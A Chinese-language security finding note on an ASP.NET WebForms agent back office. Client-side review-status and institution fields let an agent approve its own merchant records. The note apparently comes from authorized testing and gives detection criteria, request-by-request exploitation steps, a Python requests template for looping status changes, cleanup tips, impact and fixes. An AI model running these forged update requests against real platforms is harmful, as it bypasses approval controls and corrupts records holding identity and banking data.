# ASP.NET WebForms 业务后台：审核状态 radio 客户端可控 → 代理商自审自批

## 判据
- 业务后台（代理商/商户门户类 ASP.NET WebForms）详情/编辑页把审核状态、归属机构等本应平台侧持有的字段渲染为可交互控件（radio/select 无 disabled）。
- 服务端 Update 以 `__EVENTTARGET=<Button>$ButtonUpdate` 回传驱动，提交体里 recflg/dailishang 直接取客户端值。
- 登录后 GET 新增页（如 /XxxAdd.aspx?mainmenuid=28），解析 radio：四档状态 A/B/C/E 全部无 disabled 即命中。

## 打法（分润宝系 wdsd 实测，2026-11-04）
1. 登录：POST / Name&Pwd（先 GET 取 __VIEWSTATE/__VIEWSTATEGENERATOR）→ 302 /home.aspx。
2. 新增页 POST：recflg=C + Controlbutton1$ButtonAdd=保存 → alert('添加成功')，记录直接以「审核通过」入库（一步伪造）。
3. 已有记录改状态：GET /XxxAdd.aspx?id=<GUID> 取 VIEWSTATE → POST __EVENTTARGET=Controlbutton1$ButtonUpdate&hidid=<GUID>&recflg=C&dailishang=<机构>&shname&mobile → alert('更新成功')；列表 /Xxx.aspx?mainmenuid=<审核通过>&recflg=C 出现、待审核页消失。循环即批量。
4. 附加：dailishang（归属机构）提交任意值（含不存在的 JG000099）仍更新成功，记录脱离原机构所有列表（孤儿数据）；UPDATE WHERE 仅按 id，无归属校验。

## 利用与清理模板（python requests）
```python
vs = re.search(r'__VIEWSTATE" value="([^"]*)"', s.get(f"{BASE}/XxxAdd.aspx?id={rid}").text).group(1)
vg = re.search(r'__VIEWSTATEGENERATOR" value="([^"]*)"', ...).group(1)
s.post(f"{BASE}/XxxAdd.aspx?id={rid}", data={..., "__EVENTTARGET":"Controlbutton1$ButtonUpdate",
       "hidid":rid, "recflg":"C", "dailishang":"JG000010", ...})  # 循环改回 recflg="A" 还原
```
坑：
- requests 直连需 trust_env=False，否则吃系统代理返回 407（resp_len 30）。
- 列表行商户名与 id 在不同单元格，正则抓 <tr> 整行再拆 <td>。
- 改 dailishang 为假值后记录从列表消失，须按详情页直连 GUID 恢复，别丢记录。
- 测试记录用带标记的 shname（如 utilx-p1）便于事后清理与厂商核对。

## 危害口径
平台审核闸门被提交方完全绕过：任何代理商零成本批量伪造「审核通过」商户（身份证/银行卡/营业执照影像同表单承载）；状态/归属篡改无审计拦截。

## 修复
recflg 代理商侧只读；Update 按角色白名单过滤字段 + 状态机单向校验；dailishang 取会话绑定值；WHERE 限定 id+机构；审核动作落审计日志。